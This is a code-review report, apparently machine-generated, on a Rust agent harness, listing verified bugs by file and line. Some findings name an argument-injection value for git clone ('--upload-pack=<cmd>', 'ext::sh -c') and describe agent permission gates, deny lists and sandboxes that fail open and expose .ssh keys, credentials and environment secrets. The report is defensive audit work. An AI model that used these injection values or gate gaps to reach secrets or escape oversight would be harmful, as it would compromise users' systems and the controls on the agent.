- [src/tools/git_tools.rs:770](src/tools/git_tools.rs:770) — **security**: The `url` parameter of `git_clone` is passed to `git clone` with no validation at all (no scheme check, no leading-dash/option-injection guard, unlike GitPush/GitPull/GitDiff which reject leading '-' in remote/branch/commit); a value such as `--upload-pack=<cmd>` or a `ext::sh -c ...` transport string lets an attacker-influenced url achieve arbitrary command execution on clone, a class of git arg…
  - verifier: Line 770 matches verbatim; url is pushed with zero validation (no leading-dash or scheme check), unlike GitPushTool/GitPullTool (remote/branch reject leading '-' at lines 465,474,544,553) and GitDiffTool (commit at line 242). GitCloneTool is registered and reachable (tools/mod.rs:1418), and the cod…
- [src/tools/harness_gate.rs:175](src/tools/harness_gate.rs:175) — **security**: This default isolated-subagent deny list names the tools `write_file`/`edit_file`, but the actually-registered file-mutation tools in this crate are named `write` and `edit` (see file_tools.rs `WriteTool::name()` -> "write", `EditTool::name()` -> "edit"). Every other gate in the codebase that reasons about file mutation (src/tools/mod.rs:551, registry.rs:1465, harness/permissions.rs:145, company_…
  - verifier: Line 175 matches verbatim; WriteTool::name() and EditTool::name() in file_tools.rs return "write"/"edit" (confirmed lines 253, 427), and decision_for_tool is called with the raw dispatched call.name (registry.rs:2809, 3373). Every sibling gate (mod.rs:551, permissions.rs:145, registry.rs:1465, pre_…
- [src/tools/registry.rs:570](src/tools/registry.rs:570) — **stub-or-fake**: execute_tool_program_preflight's step-executor closure returns success:true unconditionally regardless of tool name or effect, so ProgramExecutor::execute (harness/tool_program.rs) can never produce a failing step for this call. The `if !program.success { return Err("runtime policy denied by ToolPro...") }` check at ~line 2223 is therefore dead code that can never deny a call, giving the false im…
  - verifier: Verified: the closure at registry.rs:566-577 ignores step.tool/step.effect and always returns success:true; ProgramExecutor::execute_structured (harness/tool_program.rs) with a single always-succeeding step and no output_schema/conditions can never set ProgramResult.success=false, so the `if !progr…
- [src/tools/schema_catalog_tools.rs:76](src/tools/schema_catalog_tools.rs:76) — **security**: company_id comes straight from the tool-call parameters (schema declares it as an unconstrained string, resolved by resolve_company_id_param in company_tool_http.rs with only whitespace-trimming, no UUID/format validation) and is interpolated into the URL path unescaped, unlike every other string parameter in this same file (q, source_id, table_schema, table_name are all passed through urlencodin…
  - verifier: Verified at src/tools/schema_catalog_tools.rs:76 exactly as quoted; company_id comes from agent tool-call params (company_id_from_params -> resolve_company_id_param in company_tool_http.rs:47, which only trims whitespace, no format/UUID check) and inject_company_tool_defaults only fills it in when …
- [src/tools/secret_scanner.rs:212](src/tools/secret_scanner.rs:212) — **logic-error**: The doc comment promises duplicate secrets are found by 'hashing the matched line's normalized content', but `fingerprint` is called on `loc` (the file:line location string), not the matched text, so the key already includes the unique file path and can only collide if the exact same file is scanned twice. Cross-file duplicate detection — the stated purpose of `scan_files` — therefore never actua…
  - verifier: Confirmed at exact line 212: `fingerprint(pat_name, loc)` hashes `loc` (the `path:line` string), which is unique per file, so `seen.get(&(pat_name, fp))` can only hit if the identical file+line is scanned twice; the doc comment's claim of cross-file duplicate detection is false.
- [src/tools/security.rs:562](src/tools/security.rs:562) — **security**: When `p` does not yet exist (the common case for creating a new file), `canonicalize()` fails and `canon` falls back to the raw, possibly relative path; `canon.strip_prefix(&home)` then simply cannot match an absolute `home`, so the function silently returns `Ok(())` (allowed) instead of detecting the path is under a blocked home directory. A relative target such as `.ssh/new_key` (resolved again…
  - verifier: Confirmed at exact line 562; traced the only caller (thread_workspace.rs:224-225, the no-active-workspace branch) and a relative target like `.ssh/new_key` from `expand_user_path_hint` stays relative, so `canon.strip_prefix(&home)` errors and the function returns `Ok(())`, bypassing every subsequen…
- [src/tools/system_tools.rs:126](src/tools/system_tools.rs:126) — **security**: `env` with `list: true` dumps the entire process environment verbatim to the caller with no redaction, undoing the elaborate 'never inherit secrets' hardening built in subprocess_env.rs (HSM_* flags, DB URLs, API keys). The registry classifies this branch as plain `read_only`/`safe` with no approval gate (registry.rs/mod.rs only special-case the `set` branch), so it requires no authorization to e…
  - verifier: Confirmed exact line and confirmed via mod.rs's `canonical_tool_effect`/`ToolAnnotations::for_tool`: `env` is classified `read_only`/`safe`/approval `none` unless the params carry `set` as an object, so `list: true` gets no approval gate and dumps the full unredacted `std::env::vars()`.
- [src/tools/system_tools.rs:711](src/tools/system_tools.rs:711) — **security**: Unlike `ListDirectoryTool` and `FindTool` in this same file/module, `search_files`'s glob loop never calls `deny_untrusted_workspace_path` on the matched entries, so a recursive `name_pattern` (glob supports `**`) can read and return the contents of `.env`, `.git-credentials`, or `.ssh/*` files sitting inside the (otherwise workspace-confined) search root. `content_pattern` then happily surfaces …
  - verifier: Confirmed exact line; `ListDirectoryTool`'s two branches (lines 462, 493) both call `deny_untrusted_workspace_path` on each glob/dir entry but `SearchFilesTool`'s loop at 711 has no such call anywhere in the function, so `.env`/`.git-credentials`/`.ssh/*` entries under the search root are read and …
- [src/tools/system_tools.rs:987](src/tools/system_tools.rs:987) — **security**: `archive_create`'s `output` and `files` parameters are passed straight to `zip`/`tar` without ever going through `crate::harness::resolve_tool_fs_path` (which `archive_extract` does use for both its paths), so this tool has no workspace confinement and no `deny_sensitive_tool_path`/`deny_untrusted_workspace_path` check. An agent can archive arbitrary absolute paths (e.g. `~/.ssh`) into an output …
  - verifier: Confirmed exact line; `ArchiveCreateTool::execute` takes `output`/`files` straight from params and passes them to `zip`/`tar` with zero calls to `resolve_tool_fs_path`/`deny_sensitive_tool_path`/`deny_untrusted_workspace_path`, unlike `ArchiveExtractTool` which resolves both `archive` and `destinat…
- [src/tools/text_tools.rs:56](src/tools/text_tools.rs:56) — **stub-or-fake**: `text_replace`'s description promises 'supports regex if regex=true', but this file never imports or uses a regex engine at all — the `use_regex` branch does a plain literal `split`/`join`, byte-for-byte identical in behavior to the non-regex path. A caller passing an actual regex pattern (e.g. `\d+`) gets a literal, near-always-failing string search instead of pattern matching, with no error or …
  - verifier: Confirmed exact line; grepped the whole file for `regex` and found no `regex` crate import or use anywhere in text_tools.rs — the `use_regex` branch is byte-for-byte the same `split`/`join` as the literal path, silently ignoring the documented regex feature.
- [src/tools/text_tools.rs:399](src/tools/text_tools.rs:399) — **logic-error**: All four truncation branches slice `text` by raw byte offset (`length`, `length - 3`, `text.len() - length`, `text.len() - length + 3`) without checking UTF-8 char boundaries, so any non-ASCII text whose cut point lands inside a multi-byte character panics (e.g. `text = "a".repeat(9) + "é" + "b".repeat(5)`, `length = 13` panics on `&text[..10]`, which is mid-character). This is a straightforward …
  - verifier: Confirmed exact line and code; the given repro (9 ASCII bytes + 'é' [2 bytes] + 5 ASCII bytes, length=13) makes byte index 10 land inside the 2-byte 'é' at bytes 9..11, so `&text[..length-3]` = `&text[..10]` panics on a char-boundary violation — all four slice expressions in the function have the s…
- [src/tools/web_search.rs:478](src/tools/web_search.rs:478) — **stub-or-fake**: When the DuckDuckGo HTML regex finds zero results, instead of returning an error the tool fabricates a fake `SearchResult` ('Search results available', url `https://duckduckgo.com`) and returns it as a normal successful result via `ToolOutput::success`. The caller/agent has no way to distinguish this placeholder from a real search hit, i.e. a parsing failure is silently presented as a completed, …
  - verifier: The quoted line is at 478, not 477 (477 is the `results.push(SearchResult {` opener immediately above it); substance confirmed — `parse_duckduckgo_html` returns `Ok(results)` with this fabricated entry when the regex finds nothing, and `execute()` only distinguishes success/error via `Err`, so this…

## can1357-style code

Low-level, reverse-engineer-style lines (the fingerprint of oh-my-pi's author). *Justified* = rationale present and
the code is correct; *unjustified* = cargo-culted, wrong, or brittle without a guard.

### Unjustified (9)

- [src/agent_core/transport.rs:47](src/agent_core/transport.rs:47) [medium]: This hand-rolled parser absorbs loose LLM output by treating any JSON object with a 'name' or 'tool' key as a tool call, anywhere in the reply or in a ```json block. An ordinary JSON answer such as {"name":"Alice"} becomes a tool call, and normalize_tool_name accepts any non-empty string, so the only guard is the late…
- [src/coder_assistant/tools.rs:1889](src/coder_assistant/tools.rs:1889) [medium]: This sniffs sandbox-exec's undocumented exit code 71 (EX_OSERR) plus an stderr substring to decide to re-run the command unsandboxed, with no comment or guard. It is a brittle heuristic over a deprecated private macOS tool that gates a fail-open path.
- [src/company_os/attended_session.rs:141](src/company_os/attended_session.rs:141) [medium]: The master fd is created without FD_CLOEXEC, and std/tokio Command does not close inherited descriptors, so every later child the process spawns inherits this session's pty master. Another session's sandboxed CLI could then read or inject keystrokes into this terminal, the same cross-session exposure the device-name l…
- [src/company_os/attended_session.rs:217](src/company_os/attended_session.rs:217) [medium]: Slave descriptors, including the `_slave` retained for the session's lifetime, are opened without O_CLOEXEC, so every other process spawned meanwhile inherits write access to this tty. That bypasses the Seatbelt path-based grant of exactly one device per session.
- [src/company_os/vcs_broker.rs:3015](src/company_os/vcs_broker.rs:3015) [medium]: Unlike every other pinned directory in this file (which uses `open_broker_directory` with O_NOFOLLOW/O_DIRECTORY and a dev/ino identity recheck), this dirfd for the fd-relative `renameat` is opened with a plain `std::fs::File::open` that follows symlinks and never revalidates identity, even though the adjacent comment…
- [src/company_os/webauthn.rs:267](src/company_os/webauthn.rs:267) [medium]: These three helpers reach past webauthn-rs's public API into its private serde representation via JSON pointers (`/cred/counter`, `/cred/backup_eligible`, `/cred/backup_state`) and silently fall back to 0/false on any lookup or type-coercion miss. `passkey_counter` feeds a clone-detection comparison in webauthn_api.rs…
- [src/harness/thread_workspace.rs:269](src/harness/thread_workspace.rs:269) [medium]: `HarnessTurnCleanup` stores a `&mut ToolRegistry` as a bare `usize` to dodge the `Send` bound on an enclosing async future, then dereferences it as a raw pointer in `Drop`; casting to `usize` fully erases the borrow so the compiler cannot enforce that `registry` outlives the guard. The single current call site (`enhan…
- [src/api/openai_v1.rs:136](src/api/openai_v1.rs:136) [low]: The completion and session id mixes second-resolution time with the address of a stack local, which is identical for same-depth calls on the same worker thread, so concurrent requests within one second get the same id. The rationale about avoiding 'a heavy RNG dependency' is false: uuid is imported in this same file.
- [src/bin/hsm_vcs_broker_supervisor.rs:71](src/bin/hsm_vcs_broker_supervisor.rs:71) [low]: The capability-scrubbing store precedes the Vec's dealloc and can be removed by dead-store elimination; it is not a volatile or zeroize write. The parsed `serde_json::Value` and `VcsBrokerRequest` still hold the capability_hash unzeroed, so the "never copies capability material" hygiene is not delivered.

### Justified (48)

- [src/autocontext/agent_loop.rs:729](src/autocontext/agent_loop.rs:729) [medium]: This hand-rolled parser absorbs free-form LLM plans without guards: trailing text after ')' ends up in the tool name ("web_search) then summarize"), and line 740 strips leading digits from real descriptions ("3D render" -> "D render"). No tool-name allowlist is applied before execution.
- [src/coder_assistant/agent_loop.rs:122](src/coder_assistant/agent_loop.rs:122) [medium]: This is a hand-rolled regex/JSON-sniffing parser built to absorb loose LLM output, with pi-style schema aliasing (oldText/newText, file_path→path) next to pi_ai_compat. It has no positional or nesting guard, so it reorders calls and executes nested or quoted tags.
- [src/company_os/company_memory_hybrid.rs:2245](src/company_os/company_memory_hybrid.rs:2245) [low]: This hand-rolled parser for LLM rerank output takes only the first whitespace token as the float, so common replies like "Score: 0.8" or "0.8." become 0.0 with nothing flagging it. It is brittle and has no fallback or telemetry.
- [src/batch_runner.rs:2098](src/batch_runner.rs:2098) [info]: Hand-mixed seed derivation using SplitMix64 and xorshift* multipliers. It is sound enough because StdRng::seed_from_u64 applies its own expansion, and with sample=0 it deliberately reproduces base_rng's stream.
- [src/bin/hsm_hil_eval.rs:318](src/bin/hsm_hil_eval.rs:318) [info]: This hand-rolled, string- and escape-aware byte-level brace matcher digs JSON out of free-form LLM replies. Scanning bytes is sound because every delimiter is ASCII, but its caller (line 310) has the infinite-loop bug reported above.
- [src/bin/hsm_vcs_broker.rs:63](src/bin/hsm_vcs_broker.rs:63) [info]: Raw libc euid/egid are read to bind the broker vault to its dedicated identity. geteuid/getegid cannot fail and have no preconditions, so the unsafe is sound even without a SAFETY comment.
- [src/bin/hsm_vcs_broker_probe.rs:146](src/bin/hsm_vcs_broker_probe.rs:146) [info]: A raw euid check gates the root-only prepare/verify steps (also at lines 279 and 469). The call is infallible and sound.
- [src/bin/hsm_vcs_broker_supervisor.rs:48](src/bin/hsm_vcs_broker_supervisor.rs:48) [info]: stdout is dup'ed for SCM_RIGHTS donation; the fresh owned fd makes `from_raw_fd` sound and the dup result is checked. There is no fstat/S_ISSOCK guard that stdout is actually a Unix socket, and there is no SAFETY comment.
- [src/bin/hsm_workspace_clone_bench.rs:240](src/bin/hsm_workspace_clone_bench.rs:240) [info]: A hand-rolled xorshift64 seeded with the golden-ratio constant generates deterministic, incompressible fixture bytes. The state can never be zero for these seeds, and the purpose is documented in the module header.
- [src/bin/hsm_workspace_clone_bench.rs:331](src/bin/hsm_workspace_clone_bench.rs:331) [info]: Raw fstatvfs is called with MaybeUninit to measure real free blocks; `assume_init` runs only after the return code is checked, and f_frsize falls back to f_bsize. It is sound, though on a shared filesystem the free-byte deltas also include other processes' writes.
- [src/coder_assistant/tools.rs:851](src/coder_assistant/tools.rs:851) [info]: A process-wide wasmtime engine disables mach-port trap handling to avoid per-engine handler threads racing into SIGABRT. The observed failure mode is documented in the comment above, so the workaround is justified.
- [src/coder_assistant/tools.rs:1783](src/coder_assistant/tools.rs:1783) [info]: The wasm ABI packs the response ptr/len into one i64 (low 32 bits ptr, high 32 bits len). The unpacked values are bounds-checked against memory.data_size and MAX_WASM_RESPONSE_BYTES before reading.
- [src/company_os/agent_file_leases.rs:206](src/company_os/agent_file_leases.rs:206) [info]: The hashline-derived design (fail-closed path validation, a fence token plus per-path generation counter to catch ABA drift in hashline snapshots) is modelled on the omp hashline approach. The rationale is documented and the fence/generation logic is correct.
- [src/company_os/attended_session.rs:101](src/company_os/attended_session.rs:101) [info]: The raw TIOCSWINSZ ioctl has a sound SAFETY note: the fd is owned and alive, and the winsize outlives the call. The retained-slave rationale for macOS ENOTTY is documented, and errno is surfaced.
- [src/company_os/attended_session.rs:174](src/company_os/attended_session.rs:174) [info]: A process-wide mutex serializes the non-reentrant ptsname static buffer and holds it across the call and the CStr copy, with a null check and a correct SAFETY argument.
- [src/company_os/bead_outbox.rs:628](src/company_os/bead_outbox.rs:628) [info]: This is a hand-rolled constant-time comparison of the executor token that XOR-folds the bytes after a length check. It is correct: it leaks only the token length, and an empty expected token is rejected.
- [src/company_os/coding_worker_runtime.rs:107](src/company_os/coding_worker_runtime.rs:107) [info]: This hand-rolled fill_buf/consume NDJSON line reader enforces the byte cap before allocating, so a hostile worker cannot force an unbounded read_line buffer. It handles CRLF and partial EOF correctly and is covered by tests.
- [src/company_os/coding_worker_runtime.rs:916](src/company_os/coding_worker_runtime.rs:916) [info]: This hand-builds a deny-default SBPL profile for the deprecated /usr/bin/sandbox-exec, with explicit ancestor-literal traversal grants and string escaping via escape_macos_sandbox_path. The rationale is documented and the profile is exercised by compiled C syscall probes in the tests.
- [src/company_os/coding_worker_runtime.rs:962](src/company_os/coding_worker_runtime.rs:962) [info]: This retry loop handles a measured Darwin quirk (EPERM rather than ESRCH for a group holding only an unreaped zombie), reaping the direct child between attempts. It matches strerror text because ProcessGroupGuard flattens errno to a String, which is brittle, but it is bounded by a 5s deadline and any mismatch falls th…
- [src/company_os/colgrep_bridge.rs:918](src/company_os/colgrep_bridge.rs:918) [info]: This is a regex scraper for zvec-grep's agent Markdown output. It is guarded correctly: raw_output is always preserved, and unrecognized output yields null results plus a parser_warning instead of a fabricated empty result set.
- [src/company_os/company_memory_hybrid.rs:648](src/company_os/company_memory_hybrid.rs:648) [info]: Strips ```json fences from LLM query-expansion output before JSON parsing, and falls back to the raw query on any failure. This absorbs malformed output correctly.
- [src/company_os/connector_oauth.rs:276](src/company_os/connector_oauth.rs:276) [info]: A hand-rolled exact-syntax loopback redirect parser that avoids URL-parser normalisation (localhost aliases, userinfo, leading zeros, fragments). It has a stated rationale and an adversarial test table, and it is correct as written.
- [src/company_os/cow_shell_adapter.rs:360](src/company_os/cow_shell_adapter.rs:360) [info]: Hand-assembles a macOS Seatbelt (sandbox-exec) profile string — deny-by-default, canonicalized allow-listed executables, network denied, staging root scoped read/write — to contain the staged compatibility shell process. This is exactly the reverse-engineer-grade OS-containment fingerprint the review calls out, and th…
- [src/company_os/governed_diff_review.rs:57](src/company_os/governed_diff_review.rs:57) [info]: The module implements collision-safe, content-hash line anchoring (Hashline AnchorRef/Snapshot, domain-separated SHA-256 fence fingerprinting, generation/fence ABA-drift detection, exact-match anchor multiplicity checks) squarely in the can1357/hashline fingerprint area; the design is sound, fail-closed on every drift…
- [src/company_os/http_company_passport.rs:1229](src/company_os/http_company_passport.rs:1229) [info]: Hand-rolled bounded inspection of an untrusted ZIP/OOXML upload: caps entry count (2048), rejects any entry whose enclosed_name() indicates an unsafe/traversal path, and accumulates declared uncompressed sizes with checked_add against a 32MB ceiling before any inflate occurs. The bounds are read from zip central-direc…
- [src/company_os/mcp_transport.rs:604](src/company_os/mcp_transport.rs:604) [info]: Hand-rolled `text/event-stream` scanner (comment-line `:` skipping, `data:` accumulation across multi-line events, blank-line event boundaries, request-id matching against interleaved notifications) built to absorb whatever SSE shape a third-party MCP server actually emits rather than trusting a generic SSE crate. It …
- [src/company_os/python_ffi.rs:8](src/company_os/python_ffi.rs:8) [info]: In-process Python FFI via PyO3, correctly gated behind an opt-in `python-ffi` Cargo feature with clear module-level rationale ('Default Company OS does not initialize Python'); it uses only PyO3's safe high-level API with no unsafe blocks.
- [src/company_os/run_advisor.rs:258](src/company_os/run_advisor.rs:258) [info]: Hand-rolled extraction of the JSON object between the first '{' and last '}' to absorb a possibly-wrapped/malformed LLM response, with an explicit "none" fallback and a hard error otherwise; correct and adequately guarded for the "return JSON only" contract the system prompt imposes on the advisor model.
- [src/company_os/skill_library.rs:332](src/company_os/skill_library.rs:332) [info]: Raw openat with O_NOFOLLOW/O_DIRECTORY dirfd-relative walking closes the canonicalize-then-read TOCTOU/symlink race when serving skill documents; the SAFETY comment is accurate, the returned fd is checked before being wrapped in a File, and dedicated tests exercise symlinked roots, directories, and files being rejecte…
- [src/company_os/ttsr/process_adapter.rs:239](src/company_os/ttsr/process_adapter.rs:239) [info]: This permanently clears FD_CLOEXEC on sealed_file for the entire lifetime of the SealedTrainerExecutable (a long-lived adapter field), not just for one imminent exec as glibc's fexecve does; every later process this same Company OS process forks+execs for any other reason will inherit this fd unless it explicitly clos…
- [src/company_os/vcs_broker/authorization.rs:108](src/company_os/vcs_broker/authorization.rs:108) [info]: Hand-rolled SCM_RIGHTS/CMSG parsing to accept exactly one donated descriptor, reject extras, non-socket, and unconnected descriptors, and seal it with FD_CLOEXEC, entirely via raw libc structures rather than a safe abstraction. Every rejection branch (truncated ancillary data, wrong socket type, unconnected peer, more…
- [src/company_os/vcs_broker/authorization.rs:378](src/company_os/vcs_broker/authorization.rs:378) [info]: Parses the undocumented macOS LOCAL_PEERTOKEN audit_token_t layout (euid/egid/pid/pidversion at fixed word offsets) via a private getsockopt constant to cross-check getpeereid()'s uid/gid and recover pid/pid_version. The offsets match XNU's documented audit_token_t layout and the cross-check plus non-zero pid/pidversi…
- [src/company_os/vcs_broker/wire_protocol.rs:223](src/company_os/vcs_broker/wire_protocol.rs:223) [info]: Probes a macOS-specific EINVAL from setsockopt(SO_RCVTIMEO) after the peer's write end closes and falls back to a non-blocking, fail-closed read path; the accompanying comment gives a sound rationale and the behavior is deliberate, not accidental.
- [src/company_os/vcs_broker/workspace_clone/apple_clonefile.rs:99](src/company_os/vcs_broker/workspace_clone/apple_clonefile.rs:99) [info]: Raw fclonefileat(2) call through retained fds, guarded immediately beforehand by a re-stat + fd-metadata dev/ino comparison to close the TOCTOU window; the SAFETY reasoning is present and holds.
- [src/company_os/vcs_broker/workspace_clone/atomic_rename.rs:22](src/company_os/vcs_broker/workspace_clone/atomic_rename.rs:22) [info]: macOS renameatx_np(2) with RENAME_EXCL gives a kernel-atomic no-clobber rename instead of an emulated check-then-rename race, matching the module's stated 'never emulate an unavailable primitive' contract and exercised by a dedicated exclusivity test.
- [src/company_os/vcs_broker/workspace_clone/atomic_rename.rs:42](src/company_os/vcs_broker/workspace_clone/atomic_rename.rs:42) [info]: Raw SYS_renameat2 syscall (no libc wrapper exists for it) with a locally-defined RENAME_NOREPLACE flag value matching linux/fs.h, mirroring the macOS exclusive-rename primitive; correctness is pinned by a cross-platform test.
- [src/company_os/vcs_broker/workspace_clone/capacity.rs:57](src/company_os/vcs_broker/workspace_clone/capacity.rs:57) [info]: Raw fstatvfs(2) FFI call through a retained, already-validated fd to read live free space rather than trusting a cached value, paired with a checked_mul overflow guard on the result.
- [src/company_os/vcs_broker/workspace_clone/linux_reflink.rs:75](src/company_os/vcs_broker/workspace_clone/linux_reflink.rs:75) [info]: Raw FICLONE ioctl with a manually encoded ioctl number (documented against linux/fs.h) and a well-defined errno set that degrades to the recursive-copy fallback rather than hard-failing; the errno classification is pinned by a dedicated test.
- [src/console/trail_tail.rs:74](src/console/trail_tail.rs:74) [info]: Hand-rolled backward, chunked, byte-budgeted line reader that manually walks raw bytes with explicit scan/line ceilings instead of a library line reader; it is internally consistent (verified above) and covered by targeted tests for oversized/unterminated lines and bounded-scan behavior, so the approach reads as justi…
- [src/harness/owned_process.rs:64](src/harness/owned_process.rs:64) [info]: Raw libc::kill on a negative pid to signal an entire process group, with ESRCH treated as success — classic can1357-style OS-level process-tree finality; the SAFETY comment is accurate (process_group is the PID from a child spawned with process_group(0)) and the behavior is covered by three dedicated concurrency tests.
- [src/harness/posix_sandbox.rs:164](src/harness/posix_sandbox.rs:164) [info]: Hand-built macOS Seatbelt (sandbox-exec) deny-default policy string, including literal ancestor-path traversal allowances — undocumented low-level sandbox-profile authoring in the can1357 vein, but it mirrors a documented sibling implementation (services/executor's buildSeatbeltProfile) and is covered by a test assert…
- [src/harness/runtime_baseline.rs:252](src/harness/runtime_baseline.rs:252) [info]: Direct Mach task_info FFI call plus an unaligned raw-pointer read to obtain resident memory on macOS — reverse-engineer-grade OS internals usage, but gated behind cfg(target_os="macos"), paired with a safe Linux /proc/self/statm path and a None fallback elsewhere, and used only as recorded evidence, never a correctnes…
- [src/harness/seb.rs:282](src/harness/seb.rs:282) [info]: Deliberately walks up to the nearest existing ancestor, canonicalizes only that (resolving symlinks), and re-appends the still-missing suffix lexically, so filesystem scope checks (`can_read`/`can_write`) are resistant to symlink escapes and `..` traversal even for paths that don't exist yet. The technique is correct …
- [src/harness/srt_sandbox.rs:261](src/harness/srt_sandbox.rs:261) [info]: Hand-rolled POSIX single-quote escaping (close-quote, escaped literal quote, reopen-quote) applied to each argv element before handing it to `srt`, because the comment states SRT's positional mode re-joins args with spaces and runs them through a shell; the escaping sequence itself is the textbook-correct one for surv…
- [src/lcm/guideline_snapshot.rs:79](src/lcm/guideline_snapshot.rs:79) [info]: Both load_snapshot and write_snapshot use symlink_metadata (never following symlinks) to reject non-regular-file targets, then write via a pid+timestamp-nonce temp file and atomic rename, with a digest/canonical-order check on load; this is a correct, well-reasoned TOCTOU/symlink-swap guard for a file that crosses a p…
- [src/tools/agent_substrate/protocol.rs:123](src/tools/agent_substrate/protocol.rs:123) [info]: The whole file hand-writes prost message structs and gRPC path/codec plumbing by hand (no .proto/tonic-build codegen) to reimplement a third-party gRPC service from a pinned upstream commit; the header comment documents the exact schema provenance and the implementation is internally consistent (identity/atespace mism…
- [src/tools/file_revision.rs:143](src/tools/file_revision.rs:143) [info]: Raw `openat`/`flock` syscalls with `O_NOFOLLOW`/`O_DIRECTORY` and a content-hash-derived lock filename are used to build a cooperative, symlink-safe publication fence keyed off a stable path digest rather than the replaceable inode; the module doc states the SAFETY rationale, ownership/mode of the lock directory is ve…
- [src/tools/rtk_output.rs:241](src/tools/rtk_output.rs:241) [info]: Hand-rolled parser that takes an external 'rtk rewrite' subprocess's stdout, strictly requires it to begin with the literal token 'rtk' followed by whitespace, then substitutes the operator-configured binary path (shell-quoted) in its place and re-validates the resulting command with validate_bash_command(Strict) befo…

## Medium severity (477)

### `src/agent_core/agent.rs`

- [58](src/agent_core/agent.rs:58) **misleading**: Both transports serialize only role and content (transport.rs:166, 246-249), so attachments passed to send_with_attachments never reach the model. Nothing calls to_context_string to inline them either.
- [101](src/agent_core/agent.rs:101) **misleading**: Agent's EventBus is never emitted to: AgentLoop is built without with_event_sender, and nothing bridges its events to event_bus. Handlers registered through on_event are never called.

### `src/agent_core/context_cache.rs`

- [4](src/agent_core/context_cache.rs:4) **misleading**: No Transport forwards Message.cache_control: DirectTransport sends ChatMessage::new(role, content) and ProxyTransport sends only role and content. with_context_cache therefore has no effect on any provider request.

### `src/agent_core/loop_core.rs`

- [36](src/agent_core/loop_core.rs:36) **stub-or-fake**: The default transport always returns ConnectionError unless the non-default ollama-provider feature is on, and the only production caller (InvestigationEngine, built with research-tools) never calls with_transport. In default builds every AgentLoop run therefore fails.
- [164](src/agent_core/loop_core.rs:164) **logic-error**: turn_count is only reset by AgentState::clear(), and run() never resets it, so the 50-turn limit counts every LLM call across the whole conversation. A long-lived loop (InvestigationEngine calls agent_loop.run repeatedly on one state and never clears) fails every later query with TurnLimitExceeded once it reaches 50 c…
- [302](src/agent_core/loop_core.rs:302) **swallowed-error**: The checkpoint save result is discarded, so a failed persist goes unnoticed even though the type promises that 'state is saved after every turn' for resume. A later resume() then finds no checkpoint or a stale one, and the replay guard's executed_tool_calls are lost, which re-executes side-effecting tools.

### `src/api/appliance.rs`

- [355](src/api/appliance.rs:355) **security**: The exchange prefers a caller-supplied code over the callback_code captured by the state-verified callback. Once any callback has verified the state, an arbitrary authorization code can be exchanged under that flow, so the state and callback binding does nothing.
- [408](src/api/appliance.rs:408) **swallowed-error**: If persisting consumed=true fails, the handler still returns ok:true with the tokens and the state stays unconsumed on disk. The single-use guard at line 342 can then be bypassed to exchange again.
- [683](src/api/appliance.rs:683) **security**: The per-file and total unpacked limits check file.size(), which the zip header declares and the attacker controls, but io::copy is not bounded by it. A crafted archive whose header understates its size can therefore write far more than MAX_SKILL_FILE_BYTES or MAX_SKILL_UNPACKED_BYTES to disk; wrapping the reader in ta…

### `src/api/llm_stream.rs`

- [51](src/api/llm_stream.rs:51) **logic-error**: A fresh LlmClient per request resets the circuit breaker and per-provider concurrency permits on every call. openai_v1.rs:614-620 documents exactly this defect ('neither ever limited anything') and fixes it with shared_llm_client, but this SSE route was left unfixed.

### `src/api/mod.rs`

- [622](src/api/mod.rs:622) **security**: /api/health is exempt from auth (line 490), yet every call opens a brand-new Postgres pool and returns the raw connect or query error text. Unauthenticated clients can drive connection churn and read internal error details.
- [734](src/api/mod.rs:734) **security**: The approval decision's actor comes from the request body, so any holder of the shared bearer token can attribute a decision to anyone. ApprovalService::decide also writes a permanent global rule for any key, whether or not it was pending.

### `src/auth.rs`

- [139](src/auth.rs:139) **security**: The random fallback only triggers when JWT_SECRET is unset, so JWT_SECRET="" (or any short value) is accepted as the HMAC key. With an empty secret, anyone can forge tenant tokens with arbitrary permissions.
- [200](src/auth.rs:200) **misleading**: No key id is extracted: the loop below runs a full Argon2 verify against every stored key, which is O(N) password hashes per authentication.
- [217](src/auth.rs:217) **logic-error**: A single malformed stored hash aborts the whole validation with an error, so every key that iterates after it (in HashMap order) can no longer authenticate.
- [219](src/auth.rs:219) **concurrency**: CPU-heavy Argon2 verification runs inline on the async executor while holding the keys RwLock read guard, once per stored key. This blocks the worker thread and every key create or revoke writer.
- [267](src/auth.rs:267) **security**: JWT validation never re-checks the backing ApiKey's is_active or expires_at, and require_tenant_auth's check_rate_limit only checks that the key id exists. A revoked or expired key keeps authenticating for the full 24h token lifetime.
- [451](src/auth.rs:451) **logic-error**: create_api_key returns a freshly generated UUID instead of the id of the key it just created, and returns expires_at: None even when expires_days is set. Clients can never reference or revoke the key; the handler currently has no router callers.
- [619](src/auth.rs:619) **logic-error**: The credential store is rewritten in place and non-atomically, using blocking IO inside an async fn. A crash mid-write corrupts api_keys.json; teamd then logs 'starting fresh' and the next persist() overwrites the file, losing every key.

### `src/autocontext/agent_loop.rs`

- [45](src/autocontext/agent_loop.rs:45) **dead-code**: enable_distillation is never read, and the `distillation` field set by with_distillation is never used in tick or any phase, since all calls go straight to `llm`. DistillationRouter has no production callers at all; setting the flag silently does nothing.
- [251](src/autocontext/agent_loop.rs:251) **misleading**: Generation.improved is documented as 'improved on the previous' generation, but it only compares against a static threshold. A regression that stays above 0.65 is still recorded as improved.
- [712](src/autocontext/agent_loop.rs:712) **logic-error**: With the default success_threshold 0.65, failure-branch confidence peaks at 0.495, below the default hint_confidence_threshold 0.5. The 'even failures have lessons' path at line 498 therefore never persists a hint.
- [753](src/autocontext/agent_loop.rs:753) **logic-error**: Every LLM-parsed tool step gets `{"query": desc}` regardless of tool, but grep needs pattern/path, bash needs command and read_file needs path. As a result, generated tool steps fail or run with defaults (grep with pattern "" over ".").

### `src/autocontext/distillation.rs`

- [128](src/autocontext/distillation.rs:128) **swallowed-error**: route_query ignores result.timed_out on the local path and on the frontier-fallback path (line 149), so a failed call returns Ok with "" or the synthetic "[FALLBACK: ...]" text as if it were a model answer.
- [278](src/autocontext/distillation.rs:278) **misleading**: The filter keeps every ToolOutput and LlmResponse, but the harness also pushes artifacts from attempts that failed their success criteria (harness.rs:94). Rejected retry outputs therefore leak into fine-tuning data.

### `src/autocontext/harness.rs`

- [24](src/autocontext/harness.rs:24) **misleading**: The field is documented as 'Timeout per step in seconds' but is never applied, so tool and LLM steps run without any harness timeout.
- [65](src/autocontext/harness.rs:65) **logic-error**: A step that explicitly sets max_retries = 0 still gets 2 retries, so side-effecting tool steps cannot opt out of re-execution.
